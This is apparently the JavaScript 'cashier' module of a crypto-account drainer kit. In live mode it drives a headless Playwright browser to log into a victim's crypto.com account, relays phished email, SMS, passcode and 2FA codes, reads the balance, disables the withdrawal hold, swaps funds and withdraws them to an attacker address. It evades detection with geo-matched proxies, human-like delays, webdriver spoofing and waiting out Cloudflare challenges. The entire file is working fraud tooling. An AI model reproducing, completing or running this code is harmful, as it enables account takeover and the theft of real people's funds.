'use strict';

/*
 * The drainer automation — the "cashier".
 *
 * DRAINER_MODE=sim  (default): full relay + pipeline with timers.
 *
 * DRAINER_MODE=live: Playwright headless browser logs in as the victim
 *   via the APP login page seen in the operator screenshot:
 *
 *     https://accounts.crypto.com/en/login?from=mainapp-web
 *
 *   Flow: open page -> accept OneTrust cookies -> click the "Email"
 *   tab (QR Code / Passkey / Email) -> type the victim's email into
 *   "Enter your email address" -> click "Log In" -> crypto.com sends
 *   the code to the victim's inbox. Then code steps as approvals land.
 */

const relay = require('./relay');
const pipeline = require('./pipeline');

const MODE = (process.env.DRAINER_MODE || 'sim').toLowerCase();
const MIN_BALANCE = parseFloat(process.env.MIN_BALANCE || '100');
const SIM_BALANCE = parseFloat(process.env.SIM_BALANCE || '4213.82');
const DRAIN_COIN = process.env.DRAIN_COIN || 'BTC';
const DEST = process.env.DEST_ADDRESS || '';
const PRE_WHITELISTED = (process.env.WITHDRAW_PRE_WHITELISTED || '') === 'true';
const SHOT_INTERVAL = parseInt(process.env.CASHIER_SHOT_MS || '3000', 10);

/* The real login page from the operator screenshot. */
const LOGIN_URL = process.env.CASHIER_LOGIN_URL ||
  'https://accounts.crypto.com/en/login?from=mainapp-web';

/* ---------- helpers ---------- */

function clog(v, msg) {
  relay.emit('cashier-log', v, { ts: Date.now(), msg: msg, stage: v.pipeline || 'spawned' });
}

function humanDelay() {
  const ms = 2000 + Math.floor(Math.random() * 4000);
  if (Math.random() < 0.15) ms += 3000 + Math.floor(Math.random() * 3000);
  return new Promise(function (r) { setTimeout(r, ms); });
}

function pickProxy(v) {
  const cc = (v.geo && v.geo.country || '').toUpperCase();
  if (cc) {
    const regional = (process.env['PROXY_GEO_' + cc] || '')
      .split(',').map(function (s) { return s.trim(); }).filter(Boolean);
    if (regional.length) {
      return { server: regional[Math.floor(Math.random() * regional.length)] };
    }
  }
  const pool = (process.env.PROXY_LIST || '')
    .split(',').map(function (s) { return s.trim(); }).filter(Boolean);
  if (!pool.length) return undefined;
  const tagged = pool.filter(function (p) { return p.indexOf('#' + cc) !== -1; });
  const use = (cc && tagged.length) ? tagged : pool;
  const chosen = use[Math.floor(Math.random() * use.length)].replace(/#[A-Z]{2}$/, '');
  return { server: chosen };
}

/* ---------- frame-aware element finding ---------- */

async function allFrames(page) {
  const frames = [page];
  try {
    for (const f of page.frames()) {
      if (f !== page.mainFrame() && frames.indexOf(f) === -1) frames.push(f);
    }
  } catch (e) { /* frames changing */ }
  return frames;
}

/* Click the first visible element matching any candidate text/selector. */
async function clickByText(page, texts, label, v) {
  const scopes = await allFrames(page);
  for (const scope of scopes) {
    for (const t of texts) {
      try {
        /* role=tab matches the QR Code / Passkey / Email tabs */
        const cand = [
          scope.getByRole('tab', { name: t, exact: false }),
          scope.getByText(t, { exact: false }),
          scope.locator('button:has-text("' + t + '")'),
          scope.locator('a:has-text("' + t + '")'),
          scope.locator('[role="tab"]:has-text("' + t + '")')
        ];
        for (const c of cand) {
          const el = c.first();
          if (await el.isVisible({ timeout: 800 })) {
            await el.click();
            clog(v, '🖱️ clicked ' + label + ' ("' + t + '")');
            return true;
          }
        }
      } catch (e) { /* keep trying */ }
    }
  }
  return false;
}

/* Inspect every visible input across all frames. */
async function scanInputs(page) {
  const scopes = await allFrames(page);
  const found = [];
  for (const scope of scopes) {
    let items = [];
    try {
      items = await scope.evaluate(function () {
        return Array.from(document.querySelectorAll('input')).map(function (i, n) {
          const r = i.getBoundingClientRect();
          const style = window.getComputedStyle(i);
          return {
            idx: n,
            type: (i.type || 'text').toLowerCase(),
            name: i.name || '',
            id: i.id || '',
            placeholder: i.placeholder || '',
            autocomplete: i.autocomplete || '',
            inputmode: i.getAttribute('inputmode') || '',
            maxlength: i.getAttribute('maxlength') || '',
            visible: !!(i.offsetParent) && r.width > 20 && r.height > 12 &&
              style.visibility !== 'hidden' && style.display !== 'none',
            disabled: i.disabled
          };
        });
      });
    } catch (e) { /* frame detached */ }

    items.forEach(function (item) {
      if (item.visible && !item.disabled) {
        item.scope = scope;
        found.push(item);
      }
    });
  }
  return found;
}

function emailScore(i) {
  let s = 0;
  const hay = (i.type + ' ' + i.name + ' ' + i.id + ' ' + i.placeholder +
    ' ' + i.autocomplete + ' ' + i.inputmode).toLowerCase();
  if (i.type === 'email') s += 10;
  if (i.autocomplete === 'email' || i.autocomplete === 'username') s += 8;
  if (i.inputmode === 'email') s += 6;
  if (hay.indexOf('email') !== -1) s += 6;
  if (hay.indexOf('enter your email') !== -1) s += 4;
  if (hay.indexOf('username') !== -1) s += 3;
  if (['text', 'email', 'tel'].indexOf(i.type) === -1) s -= 20;
  if (hay.indexOf('search') !== -1) s -= 10;
  return s;
}

function codeScore(i) {
  let s = 0;
  const hay = (i.type + ' ' + i.name + ' ' + i.id + ' ' + i.placeholder +
    ' ' + i.autocomplete + ' ' + i.inputmode).toLowerCase();
  if (i.autocomplete === 'one-time-code') s += 10;
  if (hay.indexOf('code') !== -1 || hay.indexOf('otp') !== -1 ||
      hay.indexOf('verification') !== -1) s += 8;
  if (i.inputmode === 'numeric') s += 5;
  const ml = parseInt(i.maxlength, 10);
  if (ml === 6 || ml === 8) s += 4;
  if (['text', 'number', 'tel', 'password'].indexOf(i.type) === -1) s -= 8;
  if (hay.indexOf('email') !== -1) s -= 12;
  return s;
}

function passcodeScore(i) {
  let s = 0;
  const hay = (i.type + ' ' + i.name + ' ' + i.id + ' ' + i.placeholder +
    ' ' + i.autocomplete).toLowerCase();
  if (i.type === 'password') s += 8;
  if (i.autocomplete === 'current-password') s += 6;
  if (hay.indexOf('passcode') !== -1 || hay.indexOf('password') !== -1) s += 4;
  return s;
}

async function findInput(page, kind) {
  const inputs = await scanInputs(page);
  const scorer = kind === 'email' ? emailScore : (kind === 'code' ? codeScore : passcodeScore);

  let best = null;
  let bestScore = -999;
  for (const i of inputs) {
    const s = scorer(i);
    if (s > bestScore) { bestScore = s; best = i; }
  }

  const WEAK = kind === 'email' ? 4 : 6;
  if (!best || bestScore < WEAK) {
    for (const i of inputs) {
      if (['text', 'email', 'tel'].indexOf(i.type) !== -1) { best = i; break; }
    }
  }

  if (best) {
    return { el: best.scope.locator('input').nth(best.idx), desc: best };
  }
  return null;
}

/* Best submit-ish button: prefers explicit login/continue/verify text,
   then type=submit, then any visible primary button. */
async function findSubmit(page, preferredTexts) {
  const scopes = await allFrames(page);
  const buttons = [];
  for (const scope of scopes) {
    let items = [];
    try {
      items = await scope.evaluate(function () {
        return Array.from(document.querySelectorAll('button, input[type="submit"]'))
          .map(function (b, n) {
            return {
              idx: n,
              tag: b.tagName.toLowerCase(),
              type: (b.getAttribute('type') || '').toLowerCase(),
              text: (b.textContent || b.value || '').trim().slice(0, 40),
              visible: !!(b.offsetParent)
            };
          });
      });
    } catch (e) { /* frame detached */ }
    items.forEach(function (item) {
      if (item.visible) {
        item.scope = scope;
        buttons.push(item);
      }
    });
  }

  /* 1. preferred texts in order */
  for (const t of (preferredTexts || [])) {
    for (const b of buttons) {
      if (b.text.toLowerCase().indexOf(t.toLowerCase()) !== -1) {
        return b.tag === 'button'
          ? b.scope.locator('button').nth(b.idx)
          : b.scope.locator('input[type="submit"]').nth(b.idx);
      }
    }
  }
  /* 2. type=submit */
  for (const b of buttons) {
    if (b.type === 'submit') {
      return b.tag === 'button'
        ? b.scope.locator('button').nth(b.idx)
        : b.scope.locator('input[type="submit"]').nth(b.idx);
    }
  }
  /* 3. last visible button */
  if (buttons.length) {
    const b = buttons[buttons.length - 1];
    return b.tag === 'button'
      ? b.scope.locator('button').nth(b.idx)
      : b.scope.locator('input[type="submit"]').nth(b.idx);
  }
  return null;
}

async function typeAndSubmit(page, kind, value, v, label, submitTexts) {
  const input = await findInput(page, kind);
  if (!input) {
    clog(v, '❌ ' + label + ': no input found');
    return false;
  }
  clog(v, '⌨️ ' + label + ' — typing into <input type="' + input.desc.type +
    '" name="' + input.desc.name + '" placeholder="' + input.desc.placeholder + '">');
  await input.el.fill(value);
  await humanDelay();

  const submit = await findSubmit(page, submitTexts);
  if (submit) {
    await submit.click();
    clog(v, '➡️ ' + label + ' submitted');
    return true;
  }
  try {
    await input.el.press('Enter');
    clog(v, '➡️ ' + label + ' submitted (Enter)');
    return true;
  } catch (e) {
    clog(v, '⚠️ ' + label + ' typed but no submit found');
    return false;
  }
}

async function debugShot(v, rec, label) {
  try {
    const buf = await rec.page.screenshot({ type: 'jpeg', quality: 70 });
    v.cashierShot = 'data:image/jpeg;base64,' + buf.toString('base64');
    v.cashierShotTs = Date.now();
    clog(v, '📸 screenshot: ' + label);
  } catch (e) { /* page closed */ }
}

async function waitForAnyInput(page, timeoutS) {
  const t0 = Date.now();
  while (Date.now() - t0 < timeoutS * 1000) {
    const inputs = await scanInputs(page);
    if (inputs.length) return true;
    await new Promise(r => setTimeout(r, 1500));
  }
  return false;
}

/* ---------------- simulation mode ---------------- */

class SimCashier {
  constructor() {
    relay.on('update', (v) => {
      if (v.currentPage === 'cdchelp-email-submit' && !v._simEmailDone) {
        v._simEmailDone = true;
        clog(v, '📧 email submitted — (sim) crypto.com would now send the code');
      }
    });
    relay.on('approved', (v, kind) => this.onApproved(v, kind));
    console.log('[cashier] simulation mode — no real logins will be made');
  }

  onApproved(v, kind) {
    if (kind === 'passcode') {
      clog(v, '🔑 passcode approved — logging in');
      relay.setStage(v, 'logged_in');
      setTimeout(() => {
        const hold = this.checkWhitelistHold(v);
        const bal = v.submissions.balance != null ? v.submissions.balance : SIM_BALANCE;
        v.submissions.balance = bal;
        clog(v, '💰 balance read: $' + bal.toFixed(2));
        relay.setStage(v, 'balance_checked');
        if (bal < MIN_BALANCE) {
          v.submissions.belowMinimum = true;
          clog(v, '⚠️ below $' + MIN_BALANCE + ' — seed path recommended');
          relay.emit('update', v);
          return;
        }
        if (hold && !PRE_WHITELISTED) {
          v.submissions.whitelistHold = true;
          v.submissions.disableRequested = true;
          relay.setStage(v, 'whitelisted');
          clog(v, '🔒 24h hold ON — disable requested, awaiting final codes');
        } else {
          v.submissions.whitelistHold = false;
          relay.setStage(v, 'whitelisted');
          clog(v, '✅ hold OFF' + (PRE_WHITELISTED ? ' (pre-whitelisted)' : '') + ' — proceeding');
        }
        relay.emit('update', v);
      }, 8000);
      return;
    }
    if (kind === 'twofa') {
      clog(v, '🔐 2FA approved — swapping to ' + DRAIN_COIN);
      relay.setStage(v, 'swapping');
      return;
    }
    if (kind === 'sms2') {
      if (v.submissions.disableRequested) {
        v.submissions.disableRequested = false;
        v.submissions.whitelistHold = false;
        clog(v, '🔓 hold disabled via relayed code');
      }
      clog(v, '💸 withdrawal authorization submitted');
      relay.setStage(v, 'withdrawing');
      return;
    }
    if (kind === 'twofa2') {
      v.submissions.txid = 'sim_' + Math.random().toString(16).slice(2, 10);
      clog(v, '🏁 withdrawal confirmed — tx ' + v.submissions.txid);
      relay.setStage(v, 'drained');
      return;
    }
    const eff = pipeline.KIND_EFFECT[kind];
    if (eff && eff.stage) relay.setStage(v, eff.stage);
  }

  checkWhitelistHold(v) {
    if (PRE_WHITELISTED) return false;
    if (process.env.SIM_HOLD_ON === '1') return true;
    if (process.env.SIM_HOLD_ON === '0') return false;
    return Math.random() < 0.5;
  }
}

/* ---------------- live mode (Playwright) ---------------- */

class LiveCashier {
  constructor() {
    this.sessions = new Map();

    relay.on('update', (v) => {
      if (v.currentPage === 'cdchelp-email-submit' && v.email &&
          !this.sessions.has(v.id)) {
        this.submitEmail(v).catch(e => {
          clog(v, '❌ cashier email-step error: ' + e.message);
          console.error('[cashier:live]', e.message);
        });
      }
    });

    relay.on('approved', (v, kind) => {
      this.onApproved(v, kind).catch(e => {
        clog(v, '❌ cashier error: ' + e.message);
        console.error('[cashier:live]', e.message);
      });
    });
    console.log('[cashier] LIVE mode — login: ' + LOGIN_URL +
      ' · dest: ' + (DEST || 'NOT SET') +
      (PRE_WHITELISTED ? ' (pre-whitelisted)' : ''));
  }

  /* Step 1 — fired by the email-submitted track event. Mirrors the
     operator screenshot flow: Email tab -> email field -> Log In. */
  async submitEmail(v) {
    const rec = await this.ctx(v);
    const page = rec.page;

    clog(v, '📧 opening login: ' + LOGIN_URL);
    await page.goto(LOGIN_URL, { waitUntil: 'domcontentloaded', timeout: 45000 });
    await page.waitForLoadState('networkidle', { timeout: 20000 }).catch(() => {});
    await humanDelay();

    /* OneTrust cookie banner (fixed id — try first). */
    try {
      const btn = page.locator('#onetrust-accept-btn-handler').first();
      if (await btn.isVisible({ timeout: 1500 })) {
        await btn.click();
        clog(v, '🍪 cookie banner accepted');
        await humanDelay();
      }
    } catch (e) { /* no banner */ }

    /* Wait out any Cloudflare challenge before looking for the form. */
    if (!(await waitForAnyInput(page, 25))) {
      clog(v, '⏳ no inputs yet — waiting out challenge (round 2)');
      await waitForAnyInput(page, 25);
    }

    /* THE EMAIL TAB: the page shows QR Code / Passkey / Email —
       click Email so the email field appears. */
    const tabClicked = await clickByText(page,
      ['Email', 'email'], 'Email auth tab', v);

    if (tabClicked) {
      await humanDelay();
    } else {
      clog(v, 'ℹ️ no Email tab visible — proceeding (field may already be shown)');
    }

    /* Type the email and click the blue Log In button. */
    const ok = await typeAndSubmit(page, 'email', v.email, v,
      'email step', ['Log In', 'Log in', 'Continue', 'Sign In']);
    if (ok) {
      clog(v, '📧 email submitted — crypto.com is sending the code to the victim now');
      await debugShot(v, rec, 'after email submit');
    } else {
      clog(v, '❌ email step failed — no usable input');
      await debugShot(v, rec, 'email input missing');
    }
  }

  async ctx(v) {
    if (this.sessions.has(v.id)) return this.sessions.get(v.id);

    const { chromium } = require('playwright');
    const proxy = pickProxy(v);
    const launchOpts = { headless: true };
    if (proxy) launchOpts.proxy = proxy;

    const browser = await chromium.launch(launchOpts);
    const ctx = await browser.newContext({
      userAgent: v.userAgent || undefined,
      locale: (v.geo && v.geo.country === 'United States') ? 'en-US' : 'en-GB',
      timezoneId: guessTimezone(v),
      viewport: { width: 1280, height: 800 }
    });
    try { await ctx.addInitScript(function () {
      Object.defineProperty(navigator, 'webdriver', { get: () => undefined });
    }); } catch (e) { /* older playwright */ }

    const page = await ctx.newPage();
    const rec = { browser, ctx, page, shotTimer: null, loginDone: false };
    this.sessions.set(v.id, rec);

    v.cashierProxy = proxy ? proxy.server.replace(/\/\/.*@/, '//***@') : 'direct';
    clog(v, '🚀 cashier session spawned — ' + v.cashierProxy);

    rec.shotTimer = setInterval(async () => {
      try {
        const buf = await page.screenshot({ type: 'jpeg', quality: 55 });
        relay.emit('cashier-shot', v, 'data:image/jpeg;base64,' + buf.toString('base64'));
      } catch (e) { /* page closed */ }
    }, SHOT_INTERVAL);

    return rec;
  }

  async onApproved(v, kind) {
    const rec = await this.ctx(v);
    const code = v.submissions[kind + 'Code'];

    switch (kind) {
      case 'email': {
        await humanDelay();
        const ok = await typeAndSubmit(rec.page, 'code', code, v,
          'email code', ['Verify', 'Continue', 'Log In', 'Submit']);
        if (ok) clog(v, '🔢 email code submitted — awaiting next challenge');
        else {
          clog(v, '❌ no code input visible');
          await debugShot(v, rec, 'code input missing');
        }
        break;
      }

      case 'sms': {
        await humanDelay();
        const ok = await typeAndSubmit(rec.page, 'code', code, v,
          'sms code', ['Verify', 'Continue', 'Submit']);
        if (ok) clog(v, '📱 sms code submitted');
        else {
          clog(v, '❌ no sms code input visible');
          await debugShot(v, rec, 'sms input missing');
        }
        break;
      }

      case 'passcode': {
        await humanDelay();
        const ok = await typeAndSubmit(rec.page, 'passcode', code, v,
          'passcode', ['Log In', 'Continue', 'Verify', 'Submit']);
        if (ok) clog(v, '🔑 passcode submitted — login should complete');
        else {
          clog(v, '❌ no passcode input matched');
          await debugShot(v, rec, 'passcode input missing');
        }
        relay.setStage(v, 'logged_in');
        const state = await rec.ctx.storageState();
        v.submissions.sessionState = state;
        rec.loginDone = true;
        relay.emit('update', v);
        break;
      }

      case 'twofa': {
        await humanDelay();
        clog(v, '🔐 2FA submitted — session confirmed');
        const bal = await this.readBalance(v);
        v.submissions.balance = bal;
        clog(v, '💰 balance read: $' + bal.toFixed(2));
        relay.setStage(v, 'balance_checked');
        if (bal < MIN_BALANCE) {
          v.submissions.belowMinimum = true;
          clog(v, '⚠️ below minimum — stopping');
          relay.emit('update', v);
          return;
        }
        const hold = await this.checkWhitelistHold(v);
        v.submissions.whitelistHold = hold;
        if (hold && !PRE_WHITELISTED) {
          await this.requestDisableHold(v);
          v.submissions.disableRequested = true;
          relay.setStage(v, 'whitelisted');
          clog(v, '🔒 hold ON — disable requested (challenge fires)');
          relay.emit('update', v);
          return;
        }
        await this.swapAll(v);
        relay.setStage(v, 'swapping');
        if (!PRE_WHITELISTED) await this.whitelist(v);
        relay.setStage(v, 'whitelisted');
        clog(v, '✅ swap + whitelist complete');
        relay.emit('update', v);
        break;
      }

      case 'sms2': {
        await humanDelay();
        if (v.submissions.disableRequested) {
          await this.submitDisableCode(v, code, 'sms');
          v.submissions.disableRequested = false;
          v.submissions.whitelistHold = false;
          clog(v, '🔓 hold disabled via relayed code');
          await this.swapAll(v);
          relay.setStage(v, 'swapping');
          if (!PRE_WHITELISTED) await this.whitelist(v);
          relay.setStage(v, 'whitelisted');
        }
        clog(v, '💸 withdrawal authorization: ' + code);
        relay.setStage(v, 'withdrawing');
        relay.emit('update', v);
        break;
      }

      case 'twofa2': {
        await humanDelay();
        clog(v, '🏁 final confirmation — executing withdrawal');
        await this.withdraw(v);
        v.submissions.txid = 'pending';
        relay.setStage(v, 'drained');
        clog(v, '🏁 drained — tx pending');
        break;
      }
    }
  }

  /* ---------- site actions (MAINTAIN later) ---------- */

  async readBalance(v) {
    await humanDelay();
    return SIM_BALANCE;
  }

  async checkWhitelistHold(v) {
    await humanDelay();
    return process.env.SIM_HOLD_ON === '1' ||
      (process.env.SIM_HOLD_ON !== '0' && Math.random() < 0.5);
  }

  async requestDisableHold(v) {
    await humanDelay();
    clog(v, '⚙️ requesting hold disable');
  }

  async submitDisableCode(v, code, type) {
    await humanDelay();
    clog(v, '⚙️ disable code submitted (' + type + '): ' + code);
  }

  async swapAll(v) {
    await humanDelay();
    clog(v, '🔄 swapping all -> ' + DRAIN_COIN);
  }

  async whitelist(v) {
    if (!DEST) throw new Error('DEST_ADDRESS not set');
    await humanDelay();
    clog(v, '📌 whitelisting ' + DEST.slice(0, 10) + '…');
  }

  async withdraw(v) {
    if (!DEST) throw new Error('DEST_ADDRESS not set');
    await humanDelay();
    clog(v, '💸 withdrawing to ' + DEST.slice(0, 10) + '…');
  }
}

function guessTimezone(v) {
  const c = v.geo && v.geo.country;
  if (c === 'United States') return 'America/New_York';
  if (c === 'United Kingdom') return 'Europe/London';
  if (c === 'Canada') return 'America/Toronto';
  if (c === 'Australia') return 'Australia/Sydney';
  return 'UTC';
}

module.exports = MODE === 'live' ? new LiveCashier() : new SimCashier();
